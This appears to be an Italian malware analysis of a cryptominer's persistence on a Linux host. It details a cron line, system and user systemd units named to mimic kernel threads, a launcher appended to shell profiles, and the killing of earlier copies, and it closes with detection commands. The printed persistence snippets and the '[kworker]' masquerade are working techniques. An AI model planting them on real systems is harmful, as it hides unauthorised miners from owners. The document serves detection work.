# Persistenza (cattura del 2026-12-08 20:42 UTC)

Sei meccanismi tentati in sequenza: ognuno stampa un esito (`SVC_OK`/`SVC_FAIL`, `U_OK`/`U_FAIL`, `hook_<file>`, `CROND_WRITABLE`, `RC_WRITABLE`) che lo strumento legge dalla tabella `_mc`.

| # | Meccanismo | Comando (riassunto) | Serve root |
|---|---|---|---|
| 1 | Processo in background | `setsid nohup sh /tmp/.x/watch.sh >> /tmp/.x/watch.out &` | no |
| 2 | Crontab utente | `*/5 * * * * cd /tmp/.x && pgrep -f /tmp/.x/watch.sh ... \|\| (setsid nohup sh /tmp/.x/watch.sh ... &)` | no |
| 3 | Servizio systemd di sistema | `/etc/systemd/system/[kworker].service`, poi `daemon-reload`, `enable`, `start` | sì |
| 4 | Servizio systemd utente | `~/.config/systemd/user/kw.service`, `loginctl enable-linger` (o `touch /var/lib/systemd/linger/<utente>`), `systemctl --user enable --now kw` | no |
| 5 | Profili shell | riga di avvio aggiunta a `~/.profile`, `~/.bash_profile`, `~/.bashrc` se non contengono già `kworker` | no |
| 6 | Verifiche | `[ -w /etc/cron.d ]`, `[ -w /etc/rc.local ]`, `[ -w /etc/rc.d/rc.local ]`: solo controllo, nessuna scrittura osservata | — |

Prima di installare, lo strumento elimina le proprie copie precedenti: termina i processi con `/tmp/.x/watch.sh` nella riga di comando e quelli con eseguibile `/tmp/.x/[kworker]` o `/tmp/.x/xmrig`, poi cancella i binari.

## Unità systemd di sistema (`km.service`, copiata come `[kworker].service`)

SHA-256 `bec7c9a853ad40d30b140064537c839d57432b2a8fcc272ce0635cb538a2f006`

```ini
[Unit]
Description=System Kernel Worker
After=network.target

[Service]
Type=simple
ExecStart=/tmp/.x/[kworker] -c /tmp/.x/config.json
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
```

## Unità systemd utente (`kw.service`)

SHA-256 `e67d30bd2dfb446eb8ace3a1cf9ecbf195a2c2f2269a8a92b48189cc695c33c1`

```ini
[Unit]
Description=kw

[Service]
Type=simple
ExecStart=/tmp/.x/[kworker] -c /tmp/.x/config.json
Restart=always
RestartSec=30

[Install]
WantedBy=default.target
```

## Riga aggiunta ai profili shell

```sh
cd /tmp/.x && pgrep -f /tmp/.x/\[kworker\] >/dev/null 2>&1 || (setsid nohup /tmp/.x/[kworker] -c /tmp/.x/config.json >> /tmp/.x/run.out 2>&1 &)
```

## Mascheramento

Il nome `[kworker]` con le parentesi quadre imita i thread del kernel (`[kworker/0:1]`) nell'output di `ps`. Un thread del kernel non ha però un eseguibile: `readlink /proc/<pid>/exe` vuoto. Un processo `[kworker]` con `exe` che punta a `/tmp/.x/` è malevolo.

## Ricerca sull'host

```sh
ls -la /tmp/.x/ /etc/systemd/system/*kworker* ~/.config/systemd/user/kw.service 2>/dev/null
crontab -l -u postgres | grep watch.sh
grep -l 'kworker' ~postgres/.profile ~postgres/.bash_profile ~postgres/.bashrc 2>/dev/null
for p in /proc/[0-9]*; do e=$(readlink $p/exe 2>/dev/null); case "$e" in /tmp/.x/*) echo "$p $e";; esac; done
ss -ltnp | grep 18001
```
